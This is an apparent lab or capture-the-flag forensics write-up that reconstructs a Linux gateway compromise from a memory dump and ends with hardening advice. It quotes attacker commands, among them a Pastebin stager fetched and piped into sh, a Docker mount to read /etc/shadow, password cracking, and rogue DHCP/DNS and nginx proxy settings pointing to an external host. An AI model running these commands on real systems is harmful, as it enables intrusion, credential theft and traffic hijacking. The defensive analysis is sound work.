# SAT-TNI: Operation Invisible Tunnel — Linux Memory Forensics Investigation

**Analyst:** h4dh3s · [h4dh3s.pages.dev](https://h4dh3s.pages.dev)  
**Evidence Artifact:** `memdump.mem` (LiME Linux Physical Memory Dump)  
**Target Environment:** Debian Linux · Kernel `5.10.0-35-amd64` (`SMP Debian 5.10.237-1`)  
**Primary Toolchain:** Volatility 3 v2.28.0 · `strings` · `grep` · John the Ripper · OpenSSL  

---

## 1. Executive Summary & Mission Scope

During an incident response engagement against a compromised Debian Linux gateway (`SRNT-13`, internal address `10.129.242.175`), responders captured a full physical memory image (`memdump.mem`) using LiME (Linux Memory Extractor). Preliminary network telemetry indicated anomalous forwarding behavior, unauthorized container execution, stealth kernel persistence, and internal credential interception culminating in a software-update **Supply Chain Hijack**.

Memory forensics analysis using Volatility 3 and raw RAM carving reconstructed the complete end-to-end adversary kill chain:

1. **Initial Access:** Threat actor authenticated via SSH as unprivileged user `werni` from `10.129.233.246` (shell PID `13608`).
2. **Credential Harvesting & Privilege Escalation:** Mounted host `/etc/` into an unprivileged Alpine container (`docker run -v /etc/:/mnt -it alpine`) to read `/etc/shadow`, cracked user `jm`'s MD5-crypt password (`WATSON0`), and escalated to root via `su jm` (shell PID `22714`).
3. **Stealth Kernel Persistence (DKOM Rootkit):** Retrieved and executed a Pastebin stager (`hxxps://pastebin[.]com/raw/hPEBtinX`) to compile and load an unsigned out-of-tree kernel module (`Nullincrevenge.ko`) that unlinked itself from `linux.lsmod` via Direct Kernel Object Manipulation (DKOM).
4. **Adversary-in-the-Middle (AiTM) Infrastructure Deployment:** Enabled Linux kernel IP forwarding, added `iptables` NAT masquerading over subnet `192.168.211.0/24`, deployed a rogue DHCP/DNS server (`dnsmasq`, PID `38687`) hijacking `updates[.]cogwork-1[.]net`, and launched a host-networked Nginx reverse proxy container (`jm_proxy`) before deleting `/tmp/default.conf`.
5. **Credential Capture & Trojan Delivery:** Intercepted plaintext internal portal credentials (`mike.sullivan`) inside kernel socket buffers (`sk_buff`) and served a malicious executable (`/win10/update/CogSoftware/AetherDesk-v74-77.exe`) from upstream C2 `13[.]62[.]49[.]86:7477` to victim workstation `Parallax-5-WS-3` (`192.168.211.52`).

---

## 2. Master Investigation Findings (Q1–Q10)

| # | Investigation Objective | Verified Answer | Primary Forensic Evidence |
|---|---|---|---|
| **Q1** | Linux kernel version of memory image | `5.10.0-35-amd64` | `banners.Banners` & kernel banner strings (`Debian 5.10.237-1`) |
| **Q2** | Attacker SSH bash shell PID | `13608` | `linux.pstree`, `linux.envars` (`SSH_CLIENT`), `linux.bash` |
| **Q3** | Escalated account credentials (`user:pass`) | `jm:WATSON0` | `/etc/shadow` MD5-crypt hash cracked (`$1$jm$...`) |
| **Q4** | Full filesystem path of kernel rootkit | `/usr/lib/modules/5.10.0-35-amd64/kernel/lib/Nullincrevenge.ko` | `linux.malware.hidden_modules` + `modules.dep` cache strings |
| **Q5** | Rootkit author email in module metadata | `i-am-the@network.now` | `.modinfo` block carved around `name=Nullincrevenge` |
| **Q6** | Rogue package installed & daemon PID | `dnsmasq,38687` | `linux.bash`, `linux.pslist`, APT Page Cache logs |
| **Q7** | Compromised victim workstation hostname | `Parallax-5-WS-3` | `dnsmasq.leases`, NetBIOS `\MAILSLOT\BROWSE`, Nginx logs |
| **Q8** | Compromised user on internal portal | `mike.sullivan` | Raw HTTP `POST /index.php` carved from kernel `sk_buff` (`0xc24fc8f6`) |
| **Q9** | Malicious software-update web endpoint | `/win10/update/CogSoftware/AetherDesk-v74-77.exe` | Nginx access log, upstream C2 request, `dnsmasq` query log |
| **Q10** | Hijacked update domain & C2 redirect target | `updates.cogwork-1.net,13.62.49.86:7477` | Carved `/etc/dnsmasq.conf` & deleted `/tmp/default.conf` |

---

## 3. Reconstructed Attack Timeline & MITRE ATT&CK Mapping

| UTC Timestamp | PID / Actor | Activity Observed in Memory | ATT&CK Technique |
|---|---|---|---|
| `2025-09-03 08:16:48` | `13608` (`werni`) | Interactive SSH session from `10.129.233.246:51987`; host enumeration (`id`, `cat /etc/os-release`, `uname -a`, `ip a`, `ps aux`) | `T1021.004` Remote Services: SSH |
| `2025-09-03 08:17:25` | `13608` (`werni`) | Executed `docker run -v /etc/:/mnt -it alpine` to access host `/etc/shadow` | `T1611` Escape to Host · `T1003.008` |
| `2025-09-03 08:18:11` | `20703` -> `22714` (`jm`) | Switched user (`su jm`) using cracked password `WATSON0` to obtain UID `0` root shell | `T1078.003` Valid Accounts: Local |
| `2025-09-03 08:18:40` | `22714` (`jm`) | Downloaded and executed rootkit stager (`hxxps://pastebin[.]com/raw/hPEBtinX`), installing `Nullincrevenge.ko` | `T1014` Rootkit |
| `2025-09-03 08:19:48` | `22714` (`jm`) | Enabled IP forwarding in `/etc/sysctl.conf` (`sysctl --system`) and added `iptables` FORWARD + NAT MASQUERADE rules | `T1557` Adversary-in-the-Middle |
| `2025-09-03 08:20:31` | `22714` (`jm`) | Installed `dnsmasq` (`2.85-1+deb11u1`); configured rogue DHCP & DNS hijack in `/etc/dnsmasq.conf` | `T1557.003` DHCP Spoofing |
| `2025-09-03 08:21:30` | `38687` (`dnsmasq`) | Restarted persistent `dnsmasq` daemon under rogue config | `T1565.002` Transmitted Data Manipulation |
| `2025-09-03 08:22:03` | `22714` (`jm`) | Launched host-networked `jm_proxy` (`nginx:alpine`) pointing at `13[.]62[.]49[.]86:7477`, then ran `rm default.conf` | `T1090` Proxy · `T1070.004` File Deletion |
| `2025-09-03 08:25:48` | `192.168.211.52` | Victim `Parallax-5-WS-3` received spoofed DNS for `updates[.]cogwork-1[.]net` and fetched Trojanized `AetherDesk-v74-77.exe` | `T1195.002` Supply Chain Compromise |
| `2025-09-03 08:26:26` | `63461` (DFIR) | Forensic responder executed `sudo insmod /lime-5.10.0-35-amd64.ko` to capture `memdump.mem` | *(Forensic Acquisition Artifact)* |

---

## 4. Detailed Forensic Walkthrough

### Q1. Linux Kernel Version Identification

**Verified Answer:** `5.10.0-35-amd64`

Determining the exact kernel version is required before Volatility 3 can select or match the appropriate Intermediate Symbol Table (IST) / profile to parse Linux kernel structures reliably.

```bash
# Volatility 3 kernel banner extraction
vol.py -f memdump.mem banners.Banners

# Cross-check via raw ASCII string extraction
strings memdump.mem | grep -i "Linux version" | head -n 10
```

**Extracted Evidence:**

```text
Volatility 3 Framework 2.28.0
Offset      Banner
0x67200200  Linux version 5.10.0-35-amd64 (debian-kernel@lists.debian.org) (gcc-10 (Debian 10.2.1-6) 10.2.1 20210110, GNU ld (GNU Binutils for Debian) 2.35.2) #1 SMP Debian 5.10.237-1 (2025-05-19)
```

---

### Q2. Attacker Interactive SSH Shell PID

**Verified Answer:** `13608`

Inspecting the process hierarchy with `linux.pstree` reveals two distinct SSH login chains spawning interactive `bash` shells (`PID 13608` and `PID 63461`):

```bash
vol.py -f memdump.mem linux.pstree
vol.py -f memdump.mem linux.envars --pid 13608
vol.py -f memdump.mem linux.bash
```

**Process Hierarchy (`linux.pstree`):**

```text
systemd (1)
 └─ sshd (560)
     ├─ sshd (13585) -> sshd (13607) -> bash (13608) -> su (20703) -> bash (22714)   [ATTACKER CHAIN]
     └─ sshd (63454) -> sshd (63460) -> bash (63461) -> sudo (63483) -> insmod (63500) [RESPONDER ACQUISITION]
```

**Attribution & Exclusion of Analyst Footprint:**
1. **`linux.envars --pid 13608`:** Confirms interactive SSH origin variables `USER=werni`, `SSH_CLIENT=10.129.233.246 51987 22`, and `SSH_CONNECTION=10.129.233.246 51987 10.129.242.175 22`.
2. **`linux.bash` Command Correlation:** PID `13608` executed reconnaissance and container breakout commands (`id`, `uname -a`, `docker run -v /etc/:/mnt -it alpine`, `su jm`). By contrast, PID `63461` executed `sudo insmod /lime-5.10.0-35-amd64.ko "path=/tmp/memdump.mem format=lime"`, proving `63461` belongs to the forensic acquisition session rather than the intruder.

---

### Q3. Privilege Escalation Credentials (`su jm`)

**Verified Answer:** `jm:WATSON0`

The bash history of PID `13608` shows an unprivileged user `werni` reading host authentication material by bind-mounting `/etc/` into an interactive Alpine container, followed immediately by switching to user `jm` (`su jm` at `08:18:11 UTC`). Because Linux stores salted password hashes rather than cleartext passwords, the `/etc/shadow` record buffered in RAM was extracted directly from the memory dump:

```bash
grep -a "jm:" memdump.mem
```

**Recovered `/etc/shadow` Entry:**

```text
jm:$1$jm$poAH2RyJp8ZllyUvIkxxd0:0:0:root:/root:/bin/bash
```

The `$1$` prefix identifies **MD5-crypt** with salt `jm` and hash digest `poAH2RyJp8ZllyUvIkxxd0`. Cracked offline using John the Ripper and verified via OpenSSL:

```bash
echo '$1$jm$poAH2RyJp8ZllyUvIkxxd0' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
# Output: ?:WATSON0

openssl passwd -1 -salt jm WATSON0
# Output: $1$jm$poAH2RyJp8ZllyUvIkxxd0  (100% hash match)
```

---

### Q4. Rootkit Kernel Module Full Path

**Verified Answer:** `/usr/lib/modules/5.10.0-35-amd64/kernel/lib/Nullincrevenge.ko`

In the elevated root bash history (`PID 22714`, `08:18:40 UTC`), the attacker retrieved and piped a remote stager into `/bin/sh`:

```bash
wget -q -O- hxxps://pastebin[.]com/raw/hPEBtinX | sh
```

Standard module enumeration (`linux.lsmod`) failed to show an unauthorized module because the rootkit used **Direct Kernel Object Manipulation (DKOM)** to unlink itself from the kernel module linked list. Scanning unlinked kernel allocations with `linux.malware.hidden_modules` surfaced the hidden driver:

```bash
vol.py -f memdump.mem linux.lsmod
vol.py -f memdump.mem linux.malware.hidden_modules
```

**`linux.malware.hidden_modules` Output:**

```text
Offset          Module Name     Code Size  Taints                        File Output
0xffffc0aa0040  Nullincrevenge  0x4000     OOT_MODULE,UNSIGNED_MODULE    N/A
```

*(Note: `vmw_vsock_virtio_transport_common` also appeared without taint flags and was ruled out as a benign VMware hypervisor transport driver; `Nullincrevenge` carries both `OOT_MODULE` and `UNSIGNED_MODULE` taints.)*

Searching RAM Page Cache for Debian `modules.dep` entries yielded the relative module path:

```bash
strings memdump.mem | grep "Nullincrevenge.ko"
# Output: kernel/lib/Nullincrevenge.ko:
```

Combining the standard Debian kernel module directory `/usr/lib/modules/<kernel_version>/`, the verified kernel version from **Q1** (`5.10.0-35-amd64`), and the `modules.dep` entry establishes the exact on-disk path:

```text
/usr/lib/modules/5.10.0-35-amd64/kernel/lib/Nullincrevenge.ko
```

---

### Q5. Rootkit Author Email Address

**Verified Answer:** `i-am-the@network.now`

Linux kernel objects (`.ko`) embed compile-time metadata in an ELF `.modinfo` section (`author=`, `description=`, `license=`, `vermagic=`). Carving strings centered around `name=Nullincrevenge` recovered the intact `.modinfo` block from RAM:

```bash
strings memdump.mem | grep -a -C 5 "name=Nullincrevenge"
```

**Extracted `.modinfo` Block:**

```ini
description=NULLINC REVENGE IS COMING...
license=GPL
author=i-am-the@network.now
depends=
retpoline=Y
name=Nullincrevenge
vermagic=5.10.0-35-amd64 SMP mod_unload modversions
```

---

### Q6. Network Reconfiguration, Rogue Package & Daemon PID

**Verified Answer:** `dnsmasq,38687`

Reconstructing the root bash history (`PID 22714`) exposes the attacker turning the compromised server into an Adversary-in-the-Middle (AiTM) NAT router and rogue DHCP/DNS server:

```bash
[2025-09-03 08:19:48 UTC] nano /etc/sysctl.conf
[2025-09-03 08:20:04 UTC] sysctl --system
[2025-09-03 08:20:15 UTC] iptables -A FORWARD -i ens224 -o ens192 -j ACCEPT
[2025-09-03 08:20:15 UTC] iptables -A FORWARD -i ens192 -o ens224 -m state --state ESTABLISHED,RELATED -j ACCEPT
[2025-09-03 08:20:16 UTC] iptables -t nat -A POSTROUTING -s 192.168.211.0/24 -o ens192 -j MASQUERADE
[2025-09-03 08:20:31 UTC] apt install -y dnsmasq
[2025-09-03 08:20:50 UTC] rm /etc/dnsmasq.conf
[2025-09-03 08:20:56 UTC] nano /etc/dnsmasq.conf
[2025-09-03 08:21:23 UTC] systemctl enable --now dnsmasq
[2025-09-03 08:21:30 UTC] systemctl restart dnsmasq
```

**Process Verification (`linux.pslist`) & Page Cache Correlation:**
- **Active Daemon (`linux.pslist`):** `PID 38687`, `PPID 1`, `COMM dnsmasq`, `UID 106`, `GID 65534`, `CREATE TIME 2025-09-03 08:21:30 UTC`.
- **Linux Page Cache Logs (`/var/log/apt/history.log` & `auth.log`):**
  ```text
  Start-Date: 2025-09-03  04:20:32
  Commandline: apt install -y dnsmasq
  Install: dnsmasq:amd64 (2.85-1+deb11u1)...
  End-Date: 2025-09-03  04:20:34

  Sep 3 04:20:33 SRNT-13 useradd[35696]: new user: name=dnsmasq, UID=106, GID=65534
  Sep 3 04:20:34 SRNT-13 dnsmasq[36216]: started, version 2.85 cachesize 150
  ```
- **Temporal PID Resolution:** `PID 36216` was a transient daemon spawned by Debian's `postinst` hook immediately after package installation (`08:20:34 UTC`, displayed as `04:20:34` local syslog offset). After overwriting `/etc/dnsmasq.conf`, the attacker executed `systemctl restart dnsmasq` at `08:21:30 UTC`, terminating `36216` and spawning the active rogue daemon **`PID 38687`**.

---

### Q7. Compromised Victim Workstation Hostname

**Verified Answer:** `Parallax-5-WS-3`

Workstation attribution was cross-validated across three independent in-memory telemetry sources:

1. **DHCP Lease Record (`/var/lib/misc/dnsmasq.leases` in RAM):**
   ```bash
   grep -a "192.168.211." memdump_strings.txt | grep -E "^[0-9]{10} "
   # 1756891471 00:50:56:b4:32:cd 192.168.211.52 Parallax-5-WS-3 01:00:50:56:b4:32:cd
   ```
2. **NetBIOS / SMB Browser Broadcast (`\MAILSLOT\BROWSE`):**
   ```bash
   grep -a -C 3 "MAILSLOT\\\\BROWSE" memdump_strings.txt
   # SMB% ... \MAILSLOT\BROWSE ... PARALLAX-5-WS-3
   ```
3. **Docker Nginx JSON Stdout Access Log (`jm_proxy`):**
   ```json
   {"log":"192.168.211.52 - - [03/Sep/2025:08:25:48 +0000] \"GET /win10/update/CogSoftware/AetherDesk-v74-77.exe HTTP/1.1\" 200 12084 \"-\" \"AetherDesk/73.0 (Windows NT 10.0; Win64; x64)\" \"-\""}
   ```

Together, these artifacts establish that workstation `Parallax-5-WS-3` (`MAC 00:50:56:b4:32:cd`, leased IP `192.168.211.52`) both accepted the spoofed DHCP configuration and traversed the attacker's gateway.

---

### Q8. Victim Credentials Captured on Internal Portal (`City of CogWork-1`)

**Verified Answer:** `mike.sullivan`

Because the attacker enabled kernel IP forwarding and `iptables` NAT masquerading, cleartext HTTP traffic between `192.168.211.52` and the internal portal (`10.129.232.25:8081`) traversed Linux kernel **Socket Buffers (`sk_buff`)**. Unfreed socket buffer pages remained intact inside `memdump.mem` when memory was acquired.

Carving around `username=` across memory offsets `0xc24f8000–0xc24fd000` reconstructed the full HTTP session flow (`GET /` -> `GET /style.css` -> `POST /index.php` -> `GET /profile.php`):

```bash
grep -a -B 15 "username=" memdump_strings.txt
```

**Raw HTTP Request Recovered at Offset `0xc24fc8f6`:**

```http
POST /index.php HTTP/1.1
Host: 10.129.232.25:8081
Connection: keep-alive
Content-Length: 43
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36 Edg/139.0.0.0
Cookie: PHPSESSID=189b027ab0e5e10f496e57953544cd74

username=mike.sullivan&password=Pizzaaa1%21
```

- **Captured Credentials:** `mike.sullivan` / `Pizzaaa1!` (URL-decoded `%21`)
- **Victim Client:** Microsoft Edge 139 on Windows 10 x64

---

### Q9. Malicious Software-Update Download Endpoint

**Verified Answer:** `/win10/update/CogSoftware/AetherDesk-v74-77.exe`

Correlating Nginx proxy logs with `dnsmasq` query telemetry confirms the Supply Chain payload delivery vector (`AetherDesk` updater hitting `/tasks.php` recommendation -> DNS spoof -> reverse proxy download):

```bash
strings memdump.mem | grep -E "GET /.*\.exe"
strings memdump.mem | grep -a -C 2 "AetherDesk"
```

**Triple-Corroborated Delivery Evidence:**
1. **Nginx Frontend Access Log (`jm_proxy`):**
   ```text
   192.168.211.52 - - [03/Sep/2025:08:25:48 +0000] "GET /win10/update/CogSoftware/AetherDesk-v74-77.exe HTTP/1.1" 200 12084 "-" "AetherDesk/73.0 (Windows NT 10.0; Win64; x64)" "-"
   ```
2. **Nginx Upstream Proxy Request to C2:**
   ```http
   GET /win10/update/CogSoftware/AetherDesk-v74-77.exe HTTP/1.0
   Host: jm_supply
   Connection: close
   Accept: */*
   User-Agent: AetherDesk/73.0 (Windows NT 10.0; Win64; x64)
   ```
3. **`dnsmasq[38687]` Spoofed DNS Query Log:**
   ```text
   Sep 3 04:25:48 dnsmasq[38687]: query[A] updates.cogwork-1.net from 192.168.211.52
   Sep 3 04:25:48 dnsmasq[38687]: config updates.cogwork-1.net is 192.168.211.8
   ```

---

### Q10. Hijacked Update Domain & External C2 Upstream Target

**Verified Answer:** `updates.cogwork-1.net,13.62.49.86:7477`

Even though the attacker deleted `/tmp/default.conf` immediately after starting `jm_proxy` (`docker run -d --name jm_proxy --network host -v $(pwd)/default.conf:/etc/nginx/conf.d/default.conf:ro nginx:alpine` followed by `rm default.conf`), both `/etc/dnsmasq.conf` and the unlinked Nginx configuration remained resident in kernel memory caches:

```bash
strings memdump.mem | grep -a -C 10 "address=/"
strings memdump.mem | grep -a -C 10 "proxy_pass"
```

**Recovered `/etc/dnsmasq.conf`:**

```ini
interface=ens224
dhcp-range=192.168.211.30,192.168.211.240,1h
dhcp-option=3,192.168.211.8
dhcp-option=6,192.168.211.8
no-hosts
no-resolv
server=8.8.8.8
address=/updates.cogwork-1.net/192.168.211.8
log-queries=no
quiet-dhcp
quiet-dhcp6
log-facility=/dev/null
```

**Recovered `/tmp/default.conf` (Mounted into `jm_proxy`):**

```nginx
server {
    listen 80;
    location / {
        proxy_pass http://13.62.49.86:7477/;
        proxy_set_header Host jm_supply;
    }
}
```

- **Hijacked Domain:** `updates[.]cogwork-1[.]net` -> poisoned to rogue gateway `192.168.211.8`
- **External C2 Upstream:** `13[.]62[.]49[.]86:7477` (`Host: jm_supply`)

---

## 5. Defensive Hardening & Detection Coverage

- **Network & Layer-2 Controls:** Enable DHCP Snooping and Dynamic ARP Inspection (DAI) on access switches to block unauthorized DHCP servers on corporate VLANs; enforce DNSSEC or authenticated internal DNS resolvers (`D3-DNSTA`).
- **Software Supply Chain Integrity:** Require cryptographic code-signing verification and certificate pinning on all internal software auto-updaters (`AetherDesk` / internal portals) to neutralize HTTP/DNS downgrade and proxy hijacking (`D3-SCD`).
- **Container & Kernel Hardening:** Restrict `docker` group membership (preventing trivial `-v /etc/:/mnt` privilege escalation), alert on `--network host` container launches (`D3-EAL`), enforce kernel module signing (`module.sig_enforce=1`), and deploy `auditd`/`eBPF` rules covering `sysctl -w net.ipv4.ip_forward=1`, `iptables -t nat` masquerading, and rogue `dnsmasq` spawns.
- **Detection Rules:** Corresponding Sigma (`linux_mitm_systemd_container_abuse.yml`) and YARA 4.x (`linux_invisible_tunnel_artifacts.yar`) rules are published under [Detection Engineering & Threat Hunting](/detections/#rule-linux-mitm-yara).
